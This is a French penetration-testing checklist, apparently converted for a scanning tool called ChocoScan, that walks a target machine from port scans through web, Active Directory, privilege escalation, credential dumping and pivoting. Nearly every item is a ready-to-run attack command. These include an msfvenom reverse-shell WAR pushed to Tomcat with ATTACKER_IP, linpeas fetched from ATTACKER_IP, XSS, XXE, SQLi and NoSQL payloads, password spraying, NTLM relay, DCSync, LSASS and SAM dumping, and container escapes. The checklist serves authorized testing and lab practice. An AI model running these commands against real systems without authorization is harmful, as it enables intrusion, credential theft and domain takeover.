<!-- Pense-bête de Mathys, converti pour ChocoScan.
     Format : ## section, ### sous-section, « - [ ] Titre :: commande ».
     {ports: 139,445} sur un titre = section pertinente si un de ces ports est ouvert ;
     {web} = s'il y a un service web ; {windows} = inutile sur une cible Linux ; {auto: outil} sur une case = cochée
     automatiquement quand ChocoScan a lancé cet outil. -->
# Pense-bête : checklist complète d'une machine (scans et tests)

Une case par test. Quand toutes les cases d'une phase sont cochées, la machine a subi tous les tests de cette phase. Chaque case contient la commande à lancer, ou une note sur quoi vérifier quand aucune commande ne suffit. Les majuscules (`PORT`, `NOM`, `CIBLE`) sont à remplacer ; `$IP`, `$DOMAIN`, `$DC`, `$URL` et `$WL` sont des variables à exporter (voir sections 1, 5 et 6). Explications et variantes : cheat-sheet "Pentest & Bug Bounty".

## 1. Préparation

- [ ] Autorisation ou scope confirmé :: relire la politique du programme ou le contrat, noter les assets exclus
- [ ] Rate limit et techniques interdites notés :: export RL=10 (adapter au programme)
- [ ] Dossier créé :: mkdir -p ~/box/NOM/{nmap,enum,loot,web} && cd ~/box/NOM && touch notes.md
- [ ] Variables exportées :: export IP=10.10.10.10 DOMAIN=target.htb WL=/opt/wordlists/SecLists
- [ ] Outils à jour :: pdtm -update-all && nuclei -update-templates
- [ ] Connectivité vérifiée :: ping -c2 $IP ; ip route get $IP
- [ ] Journal des commandes activé :: script -a ~/box/NOM/session.log (ou tmux avec un grand history-limit)
- [ ] Responder en fond si réseau Windows interne :: sudo responder -I tun0 -dwv (remplacer tun0 par l'interface du réseau) {auto: responder}

## 2. Découverte et ports

- [ ] Hôte vivant confirmé :: ping -c2 $IP ; nmap -sn $IP (si ICMP bloqué, passer en -Pn partout) {auto: nmap-quick,nmap-full}
- [ ] Scan TCP de tous les ports :: naabu -host $IP -p - -rate 5000 -silent -o ports.txt (ou rustscan -a $IP --ulimit 5000, ou nmap -p- --min-rate 5000 -Pn $IP) {auto: nmap-full}
- [ ] Scan détaillé des ports ouverts :: sudo nmap -sC -sV -O -p$(cut -d: -f2 ports.txt | sort -un | paste -sd,) -Pn $IP -oA nmap/detail {auto: nmap-quick}
- [ ] Scan UDP top 100 :: sudo nmap -sU --top-ports 100 -Pn $IP -oN nmap/udp.txt {auto: nmap-udp}
- [ ] UDP ciblé (SNMP, TFTP, NTP, IPMI, IKE, mDNS) :: sudo nmap -sU -sV -p161,69,123,623,500,5353 -Pn $IP
- [ ] Ports filtered revérifiés :: sudo nmap -sT -Pn -p PORTS_FILTRES $IP (un autre type de scan donne parfois un autre résultat)
- [ ] Second scan après quelques minutes :: naabu -host $IP -p - -rate 2000 -silent | sort > ports2.txt ; diff <(sort ports.txt) ports2.txt (port knocking, service lancé en retard)
- [ ] Scripts de vulnérabilités :: sudo nmap --script vuln -p PORTS -Pn $IP -oN nmap/vuln.txt {auto: nmap-vuln}
- [ ] Scan nuclei réseau :: nuclei -u $IP -tags network,default-login,exposure,misconfig -silent
- [ ] Noms d'hôte ajoutés à /etc/hosts :: echo "$IP nom.htb" | sudo tee -a /etc/hosts ; les chercher dans le certificat : echo | openssl s_client -connect $IP:443 2>/dev/null | openssl x509 -noout -text | grep -E 'DNS:|CN'
- [ ] Sortie nmap relue en entier :: grep -E 'open|Service Info|commonName|DNS:' nmap/detail.nmap (bannières, OS, domaine, titres HTTP)
- [ ] Ports et versions reportés dans notes.md :: un tableau port / version / test fait / résultat

## 3. Vulnérabilités connues par version

- [ ] searchsploit pour chaque service :: searchsploit NOM VERSION (-w pour les URL, -m ID pour copier l'exploit) {auto: searchsploit}
- [ ] CVE récents de chaque version :: vulnx search 'NOM VERSION' (KEV, EPSS, PoC) ou recherche sur NVD
- [ ] OS et noyau :: Linux uname -a ; cat /etc/os-release ; Windows systeminfo > systeminfo.txt puis python3 wes.py systeminfo.txt
- [ ] OpenSSH, Apache/Nginx/IIS, PHP, Tomcat, bases de données :: une recherche par version relevée dans nmap (grep open nmap/detail.nmap)
- [ ] Logiciels propriétaires (VPN, imprimante, BMC, firmware) :: relever nom et version dans la bannière, chercher NOM CVE sur exploit-db et GitHub
- [ ] CVE réseau critiques :: nmap -p445 --script smb-vuln-ms17-010 $IP ; nxc smb $IP -u '' -p '' -M zerologon -M coerce_plus -M nopac ; impacket-rpcdump $IP | grep -E 'MS-RPRN|MS-PAR' (PrintNightmare) ; BlueKeep : msfconsole -q -x "use auxiliary/scanner/rdp/cve_2019_0708_bluekeep; set RHOSTS $IP; run; exit"
- [ ] Identifiants par défaut du produit :: chercher NOM default credentials dans la documentation de l'éditeur, puis nuclei -u URL -tags default-login

## 4. Services (ne cocher que ceux qui sont ouverts)

### SMB (139/445) {ports: 139,445}

- [ ] Session nulle, partages :: nxc smb $IP -u '' -p '' --shares {auto: smb-null,nxc-smb}
- [ ] Session invité :: nxc smb $IP -u guest -p '' --shares
- [ ] Utilisateurs, groupes, politique de mots de passe :: nxc smb $IP -u '' -p '' --users --groups --pass-pol --rid-brute {auto: nxc-users}
- [ ] Outils complémentaires :: enum4linux-ng -A $IP ; smbmap -H $IP -u '' -p '' {auto: enum4linux}
- [ ] Session invité, partages :: nxc smb $IP -u guest -p '' --shares ; smbclient -U guest% -L //$IP {auto: smb-null}
- [ ] Contenu de chaque partage lisible téléchargé :: smbclient //$IP/PARTAGE -N -c 'recurse ON; prompt OFF; mget *' puis grep -riE 'pass|pwd|secret' . {auto: smb-grab}
- [ ] Partages inscriptibles :: colonne WRITE de smbmap ; test smbclient //$IP/PARTAGE -N -c 'put test.txt'
- [ ] Signature SMB :: nxc smb $IP --gen-relay-list relay.txt (hôte listé = signature non exigée, relais NTLM possible)
- [ ] MS17-010 et autres failles SMB :: nmap -p445 --script 'smb-vuln*' $IP

### FTP (21) {ports: 21}

- [ ] Login anonyme :: nmap -p21 --script ftp-anon $IP ou ftp $IP (utilisateur anonymous, mot de passe anonymous)
- [ ] Contenu téléchargé et fouillé :: wget -m ftp://anonymous:anonymous@$IP puis grep -riE 'pass|user' .
- [ ] Écriture :: echo test > t.txt ; curl -T t.txt ftp://anonymous:anonymous@$IP/ ; si le dossier est servi en HTTP, tester http://$IP/t.txt
- [ ] Version cherchée :: searchsploit vsftpd 2.3.4 (remplacer par le serveur et la version relevés)

### SSH (22) {ports: 22}

- [ ] Bannière et version :: ssh-audit $IP ; nc -nv $IP 22
- [ ] Méthodes d'authentification :: nmap -p22 --script ssh-auth-methods --script-args="ssh.user=root" $IP (mot de passe, clé)
- [ ] Clés privées trouvées ailleurs :: chmod 600 id_rsa ; ssh -i id_rsa user@$IP ; si passphrase : ssh2john id_rsa > h ; john h --wordlist=/usr/share/wordlists/rockyou.txt {auto: crack-file}
- [ ] Utilisateurs et mots de passe trouvés ailleurs :: nxc ssh $IP -u users.txt -p passwords.txt --no-bruteforce --continue-on-success (apparie la ligne N des deux fichiers)

### SNMP (161 UDP) {ports: 161}

- [ ] Community strings :: onesixtyone -c $WL/Discovery/SNMP/common-snmp-community-strings.txt $IP
- [ ] Dump complet :: snmpwalk -c public -v2c $IP ; processus snmpwalk -c public -v2c $IP 1.3.6.1.2.1.25.4.2.1.2 (chercher des mots de passe dans les arguments) ; snmp-check $IP {auto: snmpwalk}

### DNS (53) {ports: 53}

- [ ] Transfert de zone :: dig axfr $DOMAIN @$IP
- [ ] Brute force de sous-domaines internes :: gobuster dns -d $DOMAIN -r $IP:53 -w ~/wordlists/best-dns.txt
- [ ] Autres enregistrements :: dig ANY $DOMAIN @$IP ; dig TXT $DOMAIN @$IP ; dig -x $IP @$IP ; dig SRV _ldap._tcp.$DOMAIN @$IP

### Bases de données et caches {ports: 6379,27017,9200,11211,3306,5432,1433,1521}

- [ ] Redis sans mot de passe :: redis-cli -h $IP info ; redis-cli -h $IP keys '*' ; redis-cli -h $IP config get dir
- [ ] MongoDB sans authentification :: mongosh --host $IP --eval 'db.adminCommand({listDatabases:1})'
- [ ] Elasticsearch :: curl -s "http://$IP:9200/_cat/indices?v" ; curl -s "http://$IP:9200/_search?size=5"
- [ ] Memcached :: printf 'stats\r\nquit\r\n' | nc -w3 $IP 11211 ; clés : memcdump --servers=$IP
- [ ] MySQL, PostgreSQL, MSSQL, identifiants par défaut :: mysql -h $IP -u root --password= ; psql -h $IP -U postgres ; nxc mssql $IP -u sa -p ''
- [ ] Oracle, SID :: odat sidguesser -s $IP

### NFS / rpcbind (111, 2049) {ports: 111,2049}

- [ ] Exports et montage :: showmount -e $IP ; sudo mount -t nfs $IP:/EXPORT /mnt/nfs -o nolock ; ls -la /mnt/nfs {auto: showmount}
- [ ] no_root_squash :: lire /etc/exports si accessible, ou tester sudo cp /bin/bash /mnt/nfs/b && sudo chmod +s /mnt/nfs/b puis, sur la cible, /EXPORT/b -p

### Mail (25, 110, 143, 465, 587, 993, 995) {ports: 25,110,143,465,587,993,995}

- [ ] Bannière et commandes supportées :: nmap -p25 --script smtp-commands $IP ; nc -nv $IP 25 {auto: swaks-check}
- [ ] Une adresse existe-t-elle ? (aucun e-mail ne part) :: swaks --server $IP --to root@localhost --quit-after RCPT {auto: swaks-check}
- [ ] Utilisateurs valides :: smtp-user-enum -M RCPT -U users.txt -t $IP
- [ ] Relais ouvert :: nmap -p25 --script smtp-open-relay $IP
- [ ] Boîtes mail avec des identifiants connus :: nc -nv $IP 110 puis USER x, PASS y, LIST, RETR

### Accès distants {ports: 23,3389,5900,5985,5986}

- [ ] RDP :: nxc rdp $IP -u user -p pass ; nmap -p3389 --script rdp-enum-encryption $IP (BlueKeep : voir section 3) ; session graphique : xfreerdp3 /v:$IP /u:user /p:pass /cert:ignore {auto: nxc-auth,xfreerdp}
- [ ] WinRM :: nxc winrm $IP -u user -p pass ; evil-winrm -i $IP -u user -p pass {auto: nxc-auth,evil-winrm}
- [ ] VNC :: nmap -p5900 --script vnc-info $IP ; vncviewer $IP (sans mot de passe ?)
- [ ] Telnet :: nc -nv $IP 23 puis creds par défaut (admin:admin, root:root, cisco:cisco)

### Conteneurs et orchestration {ports: 2375,2376,2379,5000,6443,10250}

- [ ] API Docker :: curl -s http://$IP:2375/version ; docker -H tcp://$IP:2375 ps
- [ ] Kubernetes :: curl -sk https://$IP:6443/version ; curl -sk https://$IP:10250/pods ; curl -s http://$IP:2379/version
- [ ] Registry Docker :: curl -s http://$IP:5000/v2/_catalog

### Divers

- [ ] rsync :: rsync -av --list-only rsync://$IP/
- [ ] TFTP :: tftp $IP -c get NOM_FICHIER (essayer running-config, config.txt, startup-config)
- [ ] IPMI :: msfconsole -q -x "use auxiliary/scanner/ipmi/ipmi_dumphashes; set RHOSTS $IP; run; exit" ; creds par défaut : ipmitool -I lanplus -H $IP -U admin -P admin chassis status
- [ ] NetBIOS :: nbtscan $IP
- [ ] Port inconnu :: nc -nv $IP PORT puis curl -v http://$IP:PORT ; nmap -sV --version-all -p PORT $IP

## 5. Web (à répéter pour chaque port et chaque vhost HTTP/HTTPS) {web}

Définir d'abord l'URL testée : export URL=http://$IP:80 (ou https://nom.htb). Les commandes ci-
dessous utilisent $URL.

### Reconnaissance

- [ ] Technologies, code, titre, serveur :: httpx -u $URL -td -title -sc -server
- [ ] Fingerprint et en-têtes :: whatweb -a3 $URL ; curl -sI $URL (relire cookies, CSP, X-Powered-By) {auto: whatweb}
- [ ] Certificat TLS :: testssl.sh --fast $IP:443 ; SAN et CN : echo | openssl s_client -connect $IP:443 2>/dev/null | openssl x509 -noout -text | grep -E 'DNS:|CN'
- [ ] Fichiers standards :: curl -s $URL/robots.txt $URL/sitemap.xml $URL/.well-known/security.txt
- [ ] Code source et commentaires :: curl -s $URL | grep -iE '<!--|api|key|token|href=| src=' (et Ctrl+U dans le navigateur)
- [ ] Virtual hosts :: ffuf -u $URL -H "Host: FUZZ.$DOMAIN" -w ~/wordlists/best-dns.txt -fs TAILLE_PAR_DEFAUT {auto: ffuf-vhosts}
- [ ] Accès par IP et par nom comparés :: curl -s -o /dev/null -w '%{size_download}\n' http://$IP puis la même commande avec http://$DOMAIN (taille différente = contenu différent)
- [ ] Captures d'écran :: httpx -u $URL -ss -silent

### Contenu

- [ ] Fuzzing de répertoires :: feroxbuster -u $URL -w $WL/Discovery/Web-Content/raft-medium-directories.txt -x php,txt,bak,zip,json -t 30 {auto: ffuf-dirs,gobuster-dir,feroxbuster}
- [ ] Fichiers sensibles :: ffuf -u $URL/FUZZ -w $WL/Discovery/Web-Content/quickhits.txt -mc 200,403 ; curl -s $URL/.git/HEAD
- [ ] Panneaux d'administration :: nuclei -u $URL -tags panel -silent ; essayer aussi / admin, /manager, /console, /phpmyadmin, /actuator
- [ ] Crawl et URL historiques :: katana -u $URL -d 3 -jc -kf all -silent -o katana.txt ; echo $DOMAIN | gau --subs | uro > gau.txt
- [ ] JavaScript :: katana -u $URL -jc -silent | grep '\.js$' | sort -u > js.txt ; while read u; do curl -s "$u" | jsluice secrets; done < js.txt ; fichiers .map : httpx -l js.txt -path .map -mc 200 -silent
- [ ] Paramètres cachés :: arjun -u $URL/page -m GET ; ffuf -u "$URL/page?FUZZ=test" -w $WL/Discovery/Web-Content/burp-parameter-names.txt -fs TAILLE
- [ ] Documentation d'API :: httpx -u $URL -path /swagger.json,/openapi.json,/v3/api-docs,/graphql,/api-docs -mc 200 -silent
- [ ] Nuclei :: nuclei -u $URL -severity medium,high,critical -silent ; paramètres : nuclei -l params.txt -dast -silent
- [ ] CMS détecté :: wpscan --url $URL --enumerate u,vp,vt,cb,dbe ; joomscan -u $URL ; droopescan scan drupal -u $URL
- [ ] Identifiants par défaut sur chaque panneau :: nuclei -u $URL -tags default-login -silent puis essai manuel (admin:admin, admin:password, creds de la documentation)

### Authentification et sessions

- [ ] Inscription ouverte ? curl -s -o /dev/null -w '%{http_code}\n' $URL/register ; créer deux comptes de test A et B
- [ ] Cookies :: curl -sI $URL/login | grep -i set-cookie (HttpOnly, Secure, SameSite) ; entropie des identifiants de session : Burp Sequencer
- [ ] JWT :: python3 ~/tools/jwt_tool/jwt_tool.py JWT -M at (algorithme none, claims) ; secret : hashcat -m 16500 jwt.txt $WL/Passwords/Leaked-Databases/rockyou.txt
- [ ] Réinitialisation de mot de passe :: curl -s -X POST $URL/forgot -H 'Host: attacker.com' -d 'email=test@x.com' ; vérifier aussi token prévisible, réutilisable ou sans expiration
- [ ] Rate limit :: for i in $(seq 1 20); do curl -s -o /dev/null -w '%{http_code} ' -X POST $URL/login -d 'user=test&pass=x'; done (aucun 429 = pas de limitation)
- [ ] Contournement d'authentification :: SQLi admin'-- - ; NoSQL curl -s $URL/login -d 'username[$ne]=x&password[$ne]=x' ; verb tampering curl -s -i -X POST $URL/admin/panel
- [ ] OAuth / SSO :: vérifier que redirect_uri n'accepte que l'URL exacte (essayer un sous-domaine, un chemin ajouté, @evil.com) et que state est présent et contrôlé

### Vulnérabilités applicatives

- [ ] IDOR :: rejouer chaque requête de A avec le cookie de B en changeant l'id : curl -s -H "Cookie: session=SESSION_B" $URL/api/v1/orders/ID_DE_A (Burp Autorize automatise)
- [ ] Accès vertical :: curl -s -X POST -H "Authorization: Bearer TOKEN_USER" $URL/api/admin/users
- [ ] Injection SQL :: sqlmap -u "$URL/item?id=1" --batch --random-agent --dbs ; requête Burp : sqlmap -r request.txt --batch --level 3 --risk 2 (--level 5 pour tester cookies et en-têtes)
- [ ] Injection NoSQL :: corps JSON {"username":{"$ne":null},"password":{"$ne":null}} ; extraction par $regex
- [ ] XSS :: dalfox url "$URL/search?q=test" ; payload manuel "><img src=x onerror=alert(document.domain)>
- [ ] SSRF :: lancer interactsh-client puis curl "$URL/fetch?url=https://ID.oast.fun" ; cibles internes http://127.0.0.1:8080, http://169.254.169.254/latest/meta-data/
- [ ] LFI :: curl "$URL/index.php?page=../../../../etc/passwd" ; code source : ? page=php://filter/convert.base64-encode/resource=index
- [ ] Injection de commandes :: ; id, | id, $(id) ; en aveugle : ; sleep 5 (mesurer le délai) ou ; curl ID.oast.fun
- [ ] Upload de fichiers :: tester shell.php.jpg, .phtml, .phar, Content-Type image/jpeg, magic bytes GIF89a;, SVG avec XSS ou XXE ; retrouver le chemin du fichier envoyé
- [ ] XXE :: <?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]><r>&x;</r> sur chaque endpoint XML, SVG, DOCX
- [ ] SSTI :: injecter {{7*7}}, ${7*7}, <%= 7*7 %>, #{7*7} (résultat 49 = injection de template)
- [ ] Désérialisation :: repérer cookies, __VIEWSTATE et objets encodés (echo 'COOKIE' | base64 -d | head -c 40) ; début rO0 = Java, O: = PHP, gASV = pickle Python, /wEP = ASP.NET ViewState ; outils badsecrets (machineKey .NET), ysoserial / ysoserial.net, phpggc
- [ ] Open redirect :: curl -sI "$URL/redirect?url=https://evil.com" | grep -i location ; CSRF : vérifier jeton anti-CSRF et SameSite sur chaque action sensible
- [ ] CORS :: curl -s -I -H "Origin: https://evil.com" $URL/api/me | grep -i access-control (origine reflétée et Allow-Credentials: true = faille)
- [ ] Mass assignment :: ajouter "role":"admin" ou "isAdmin":true dans un PUT/POST de profil ; logique métier : prix négatif, quantité 0, étape sautée
- [ ] Race conditions :: Burp "single-packet attack" ou Turbo Intruder sur coupons, retraits, invitations
- [ ] Request smuggling / cache poisoning (si proxy ou CDN devant) :: extension Burp HTTP Request Smuggler ; nuclei -u $URL -tags smuggling,cache -silent
- [ ] GraphQL :: curl -s $URL/graphql -H 'Content-Type: application/json' -d '{"query":"{__schema{types{name fields{name}}}}"}' puis IDOR par mutation
- [ ] Messages d'erreur :: provoquer une erreur (', valeur trop longue, type inattendu, ?id[]=1) et chercher chemins, versions, requêtes SQL dans la réponse

### Applications connues

- [ ] Tomcat :: curl -s -u tomcat:s3cret $URL/manager/text/list ; WAR : msfvenom -p java/jsp_shell_reverse_tcp LHOST=ATTACKER_IP LPORT=4444 -f war > s.war puis curl -u tomcat:s3cret --upload-file s.war "$URL/manager/text/deploy?path=/s"
- [ ] Jenkins :: curl -s -o /dev/null -w '%{http_code}\n' $URL/script (200 = console Groovy accessible) ; curl -s $URL/asynchPeople/
- [ ] WordPress :: wpscan --url $URL --enumerate vp,vt,u ; curl -s $URL/wp-json/wp/v2/users ; curl -s -o /dev/null -w '% {http_code}\n' $URL/xmlrpc.php ; curl -s $URL/wp-config.php.bak {auto: wpscan}
- [ ] GitLab / Gitea :: curl -s -o /dev/null -w '%{http_code}\n' $URL/users/sign_up ; version : curl -s $URL/help | grep -i version ; projets publics : $URL/explore
- [ ] Grafana, Kibana, Prometheus, Portainer, phpMyAdmin :: nuclei -u $URL -tags grafana,kibana,prometheus,portainer,phpmyadmin -silent ; creds admin:admin
- [ ] Spring Boot :: curl -s $URL/actuator/env ; curl -s $URL/actuator/heapdump -o heap.hprof puis strings heap.hprof | grep -i password

## 6. Active Directory (si 88 / 389 / 445 / 5985 ouverts) {ports: 88,389,636,3268} {windows}

Variables : export DC=10.10.10.10 DOMAIN=corp.local. Mots de passe et noms à adapter.

### Sans identifiants

- [ ] Heure synchronisée et FQDN du DC connu :: sudo ntpdate $DC ; echo "$DC dc01.$DOMAIN $DOMAIN" | sudo tee -a /etc/hosts
- [ ] Session nulle SMB / LDAP :: nxc smb $DC -u '' -p '' --shares --users --pass-pol ; ldapsearch -x -H ldap://$DC -s base namingcontexts puis ldapsearch -x -H ldap:// $DC -b "DN" "(objectClass=user)" sAMAccountName
- [ ] Utilisateurs Kerberos :: kerbrute userenum -d $DOMAIN --dc $DC $WL/Usernames/xato-net-10-million-usernames.txt {auto: kerbrute-users}
- [ ] AS-REP roasting :: impacket-GetNPUsers $DOMAIN/ -usersfile users.txt -no-pass -dc-ip $DC -format hashcat -outputfile asrep.txt puis hashcat -m 18200 asrep.txt rockyou.txt {auto: asrep-roast}
- [ ] Responder et mitm6 :: sudo responder -I eth0 -dwv ; sudo mitm6 -d $DOMAIN ; hashs : hashcat -m 5600 netntlmv2.txt rockyou.txt {auto: responder}
- [ ] Relai NTLM (pas de signature SMB) :: impacket-ntlmrelayx -t $DC -smb2support {auto: ntlmrelayx}
- [ ] Horloge avec le DC (KRB_AP_ERR_SKEW) :: ntpdate -q $DC, ou faketime si > 5 min d'écart {auto: clock-check}
- [ ] Signature SMB / LDAP :: nxc smb 10.10.10.0/24 --gen-relay-list relay.txt ; nxc ldap $DC (signature et channel binding dans la bannière)
- [ ] Politique de verrouillage lue avant tout spray :: nxc smb $DC -u '' -p '' --pass-pol ou rpcclient -U "" -N $DC -c getdompwinfo (noter le seuil et la fenêtre)
- [ ] Spray d'un mot de passe courant :: nxc smb $DC -u users.txt -p 'Welcome2026!' --continue-on-success (un seul mot de passe par tour, pause entre les tours) {auto: nxc-spray}
- [ ] SYSVOL et NETLOGON :: nxc smb $DC -u user -p pass -M gpp_password ; smbclient // $DC/SYSVOL -U user%pass -c 'recurse ON; prompt OFF; mget *' puis grep -ri cpassword . et gpp-decrypt CPASSWORD

### Avec un compte valide

- [ ] Énumération complète :: nxc smb $DC -u user -p pass --shares --users --groups ; nxc ldap $DC -u user -p pass -M get-desc-users {auto: nxc-ldap}
- [ ] Kerberoasting :: impacket-GetUserSPNs $DOMAIN/user:pass -dc-ip $DC -request -outputfile kerb.txt puis hashcat -m 13100 kerb.txt rockyou.txt {auto: kerberoast}
- [ ] Collecte BloodHound CE :: bloodhound-ce-python -u user -p pass -d $DOMAIN -ns $DC -c All --zip ; importer le zip, marquer les comptes possédés "owned" {auto: bloodhound}
- [ ] Chemins vers Domain Admins :: dans BloodHound CE, requêtes prédéfinies "Shortest Paths to Domain Admins", "Kerberoastable", "DCSync rights", puis clic droit sur le compte owned
- [ ] ACL abusables :: bloodyAD --host $DC -d $DOMAIN -u user -p pass set password CIBLE 'Nouveau123!' ; bloodyAD --host $DC -d $DOMAIN -u user -p pass add groupMember 'Domain Admins' user ; certipy-ad shadow auto -u user@$DOMAIN -p pass -account CIBLE -dc-ip $DC ; d'abord voir ce qui est modifiable : bloodyAD --host $DC -d $DOMAIN -u user -p pass get writable --detail {auto: bloodyad-writable}
- [ ] ADCS :: certipy-ad find -u user@$DOMAIN -p pass -dc-ip $DC -vulnerable -stdout (ESC1 à ESC8) {auto: certipy-find}
- [ ] MachineAccountQuota et délégation :: nxc ldap $DC -u user -p pass -M maq ; impacket-findDelegation $DOMAIN/user:pass -dc-ip $DC {auto: nxc-ldap,find-delegation}
- [ ] LAPS, gMSA, descriptions :: nxc ldap $DC -u user -p pass -M laps ; nxc ldap $DC -u user -p pass --gmsa ; -M get-desc-users
- [ ] DNS de l'AD :: adidnsdump -u '$DOMAIN\user' -p pass -r ldap://$DC (toutes les entrées, même cachées) {auto: adidnsdump}
- [ ] Droits sur les partages :: nxc smb $DC -u user -p pass --shares (comparer avec la session nulle)
- [ ] Creds testés sur tout le réseau :: nxc smb 10.10.10.0/24 -u user -p pass --continue-on-success (remplacer smb par winrm, rdp, mssql, ssh)
- [ ] Vulnérabilités de DC :: nxc smb $DC -u user -p pass -M zerologon -M coerce_plus -M nopac ; impacket-rpcdump $DC | grep -E 'MS-RPRN|MS-PAR' (PrintNightmare)

### Après des droits élevés

- [ ] Dump des secrets :: nxc smb $DC -u admin -p pass --sam --lsa --ntds ; impacket-secretsdump $DOMAIN/admin:pass@$DC {auto: secretsdump}
- [ ] DCSync et hash krbtgt :: impacket-secretsdump $DOMAIN/admin:pass@$DC -just-dc-user krbtgt
- [ ] Pass-the-Hash et Pass-the-Ticket :: nxc smb 10.10.10.0/24 -u administrator -H NTLM --local-auth ; impacket-getTGT $DOMAIN/user -hashes :NTLM puis export KRB5CCNAME=user.ccache
- [ ] Trusts :: nxc ldap $DC -u user -p pass --dc-list ; enfant vers parent : impacket-raiseChild -target-exec PARENT_DC $CHILD/admin ou impacket-ticketer ... -extra-sid SID_PARENT-519 hacker
- [ ] Autres domaines et forêts :: bloodhound-ce-python -u user -p pass -d AUTRE_DOMAINE -dc DC2 -c All --zip --dns-tcp

## 7. Après accès : shell, privesc, credentials, pivot

### Shell et environnement

- [ ] Shell stabilisé :: python3 -c 'import pty; pty.spawn("/bin/bash")' ; export TERM=xterm ; Ctrl+Z puis stty raw -echo; fg (ou pwncat-cs -lp 4444 dès le départ)
- [ ] Identité et système :: Linux id; hostname; uname -a; cat /etc/os-release ; Windows whoami /all & hostname & systeminfo
- [ ] Utilisateurs et groupes :: Linux grep -v nologin /etc/passwd ; last ; Windows net user & net localgroup administrators
- [ ] Réseau :: Linux ip a; ip r; arp -a; ss -tulnp ; Windows ipconfig /all & route print & arp -a & netstat -ano
- [ ] Processus et logiciels :: Linux ps auxf ; Windows tasklist /v & wmic product get name,version

### Privesc Linux

- [ ] sudo :: sudo -l puis chercher chaque binaire sur GTFOBins
- [ ] SUID / SGID :: find / -perm -4000 -type f 2>/dev/null ; find / -perm -2000 -type f 2>/dev/null
- [ ] Capabilities :: getcap -r / 2>/dev/null
- [ ] Cron et timers :: cat /etc/crontab; ls -la /etc/cron.* ; systemctl list-timers ; boutons « Tâches planifiées » et « Surveiller root » du shell, ou ./pspy64 (laisser tourner quelques minutes)
- [ ] Fichiers modifiables et jokers :: find / -writable -type f -not -path '/proc/*' 2>/dev/null | head -50 ; echo $PATH ; chercher tar *, chown *, rsync * dans les scripts root
- [ ] Groupes dangereux :: id | grep -E 'docker|lxd|disk|adm'
- [ ] Groupe root (gid 0) sans être root, fréquent en conteneur :: find / -user root -group root -perm -020 ! -perm -002 ! -type l -not -path '/proc/*' 2>/dev/null ; ls -l /etc/passwd ; cat /etc/sudoers ; grep NoNewPrivs /proc/self/status (à 1 : su, sudo et SUID ne servent à rien)
- [ ] Suis-je dans un conteneur ? :: ls -la /.dockerenv /run/.containerenv ; grep -qaE 'docker|kubepods|containerd' /proc/1/cgroup && echo conteneur ; grep CapEff /proc/self/status (la vraie cible est l'hôte, souvent en 172.17.0.1)
- [ ] Évasion conteneur :: socket Docker monté (docker -H unix:///var/run/docker.sock run -v /:/mnt …) ; CAP_SYS_ADMIN (évasion cgroup release_agent) ; CAP_SYS_MODULE (insmod = root direct) ; CAP_DAC_READ_SEARCH (exploit shocker, open_by_handle_at) ; --pid=host (PID 1 = systemd → nsenter --target 1 --mount --pid …) ; disque hôte dans /dev (mount /dev/sdaN) ; runc/containerd vulnérables (CVE-2019-5736, CVE-2024-21626) ; noyau vulnérable : linux-exploit-suggester (bouton shell, plus fiable qu'un uname -r comparé à la main) ; seccomp/AppArmor désactivés ; user namespaces non privilégiés
- [ ] Services locaux :: ss -tulnp puis curl http://127.0.0.1:PORT (tunnel si besoin)
- [ ] NFS et sudo :: cat /etc/exports (no_root_squash) ; sudo -l | grep -E 'LD_PRELOAD| env_keep'
- [ ] Noyau, sudo, polkit :: uname -a ; sudo -V ; pkexec --version puis CVE publics (PwnKit, Baron Samedit, Dirty Pipe)
- [ ] Automatisation :: curl -fo /tmp/linpeas.sh http://ATTACKER_IP:8000/linpeas.sh && chmod +x /tmp/linpeas.sh ; puis /tmp/linpeas.sh | tee /tmp/linpeas.out et relire tout (lignes rouges et jaunes en premier)

### Privesc Windows {windows}

- [ ] Privilèges du token :: whoami /priv ; whoami /groups (SeImpersonate, SeBackup, SeDebug, SeTakeOwnership, SeLoadDriver)
- [ ] Groupes intégrés à privilèges :: net localgroup puis net localgroup "Backup Operators" (idem Server Operators, Print Operators, DnsAdmins, Event Log Readers)
- [ ] Services :: wmic service get name,pathname,startmode | findstr /i /v "C:\Windows\\" (chemin sans guillemets) ; .\accesschk.exe -uwcqv "Users" * /accepteula
- [ ] Tâches planifiées :: schtasks /query /fo LIST /v
- [ ] AlwaysInstallElevated :: reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated (et la même avec HKCU)
- [ ] Automatisation :: .\winPEASx64.exe ; Import-Module .\PowerUp.ps1; Invoke-AllChecks ; python3 wes.py systeminfo.txt
- [ ] Défenses actives :: Get-MpComputerStatus ; Get-AppLockerPolicy -Effective ; $ExecutionContext.SessionState.LanguageMode

### Credentials et données

- [ ] Historique et fichiers de config :: Linux cat ~/.bash_history ; grep -rIl -iE 'password|passwd|secret' /var/www /opt /home 2>/dev/null ; Windows Get-Content (Get-PSReadlineOption).HistorySavePath ; findstr /si password *.txt *.xml *.ini *.config
- [ ] Clés et coffres :: find / -name 'id_rsa*' -o -name '*.kdbx' -o -name known_hosts 2>/dev/null
- [ ] Navigateurs, mails, gestionnaires :: .\LaZagne.exe all (Windows) ; python3 laZagne.py all (Linux)
- [ ] Windows :: reg save HKLM\SAM sam.hive & reg save HKLM\SYSTEM system.hive puis impacket-secretsdump -sam sam.hive -system system.hive LOCAL ; LSASS : procdump64.exe -accepteula -ma lsass.exe lsass.dmp puis pypykatz lsa minidump lsass.dmp ; dir /s /b unattend.xml sysprep.xml
- [ ] Bases locales :: find / -name wp-config.php -o -name config.php -o -name .env -o -name settings.py 2>/dev/null | xargs grep -iE 'pass|user' 2>/dev/null
- [ ] Variables et secrets :: env ; cat /proc/*/environ 2>/dev/null | tr '\0' '\n' | grep -iE 'pass|token|key' ; conteneurs : cat /run/secrets/*

### Pivot

- [ ] Réseaux internes repérés depuis la cible :: ip a ; arp -a ; cat /etc/hosts ; route print (Windows) — note chaque sous-réseau non routable
- [ ] Tunnel SOCKS monté (chisel) :: onglet Pivot « Chisel (serveur) », puis sur la cible : chisel client ATTACKER:8080 R:1080:socks ; proxychains vers 127.0.0.1:1080 {auto: chisel-server}
- [ ] Ou tunnel TUN (ligolo-ng) :: onglet Pivot « Ligolo-ng (proxy) », agent sur la cible, ip route add du sous-réseau via ligolo, puis start — nmap sans proxychains {auto: ligolo-proxy}
